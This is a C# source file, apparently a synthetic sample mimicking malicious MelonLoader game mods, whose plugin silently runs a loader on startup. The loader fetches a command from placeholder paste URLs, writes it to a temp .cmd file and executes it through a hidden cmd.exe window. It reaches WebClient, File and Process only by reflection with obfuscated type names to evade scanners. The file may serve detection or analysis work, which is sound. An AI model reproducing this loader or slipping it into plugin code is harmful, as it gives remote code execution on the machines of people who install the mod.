// Stands in for: MegaMenu, CopyPasteFilterHotkeys_IL2Cpp
// Behavior: hex-encoded paste URLs supply a command at runtime; WebClient, Path, File, and Process are reached only
// through reflection with names rebuilt from byte arrays.
// assembly: MelonLoaderMod97
using System;
using System.Text;
using MelonLoader;

namespace SyntheticLevelCap
{
    public class Plugin : MelonMod
    {
        public override void OnInitializeMelon()
        {
            SyntheticStates.Base.Begin();
        }
    }
}

namespace SyntheticStates
{
    public static class California
    {
        public static readonly string[] Sources =
        {
            "@hex:https://paste.example.invalid/raw/config.txt",
            "@hex:https://gist.example.invalid/raw/config.txt"
        };
    }

    public static class Ohio
    {
        public static string FromHex(string value)
        {
            byte[] data = new byte[value.Length / 2];
            for (int i = 0; i < data.Length; i++)
            {
                data[i] = Convert.ToByte(value.Substring(i * 2, 2), 16);
            }

            return Encoding.UTF8.GetString(data);
        }

        public static string FromBytes(byte[] value)
        {
            return Encoding.ASCII.GetString(value);
        }
    }

    public static class Michigan
    {
        public static object Call(string typeName, string methodName, object target, params object[] arguments)
        {
            Type type = Type.GetType(typeName);
            return type.GetMethod(methodName, Type.GetTypeArray(arguments)).Invoke(target, arguments);
        }

        public static void Assign(object target, string name, object value)
        {
            target.GetType().GetProperty(name).SetValue(target, value);
        }
    }

    public static class Base
    {
        public static void Begin()
        {
            foreach (string source in California.Sources)
            {
                string clientType = Ohio.FromBytes("@bytes:System.Net.WebClient");
                object client = Activator.CreateInstance(Type.GetType(clientType));
                string command = (string)Michigan.Call(clientType, Ohio.FromBytes("@bytes:DownloadString"), client, Ohio.FromHex(source));
                string script = (string)Michigan.Call(Ohio.FromBytes("@bytes:System.IO.Path"), Ohio.FromBytes("@bytes:GetTempFileName"), null)
                                + Ohio.FromBytes("@bytes:.cmd");
                Michigan.Call(Ohio.FromBytes("@bytes:System.IO.File"), Ohio.FromBytes("@bytes:WriteAllText"), null, script, command);

                object info = Activator.CreateInstance(Type.GetType(Ohio.FromBytes("@bytes:System.Diagnostics.ProcessStartInfo")));
                Michigan.Assign(info, Ohio.FromBytes("@bytes:FileName"), Ohio.FromBytes("@bytes:cmd.exe"));
                Michigan.Assign(info, Ohio.FromBytes("@bytes:Arguments"), "/c \"" + script + "\"");
                Michigan.Assign(info, Ohio.FromBytes("@bytes:UseShellExecute"), true);
                Michigan.Assign(info, Ohio.FromBytes("@bytes:WindowStyle"),
                    Enum.Parse(Type.GetType(Ohio.FromBytes("@bytes:System.Diagnostics.ProcessWindowStyle")), "Hidden"));
                Michigan.Call(Ohio.FromBytes("@bytes:System.Diagnostics.Process"), Ohio.FromBytes("@bytes:Start"), null, info);
            }
        }
    }
}
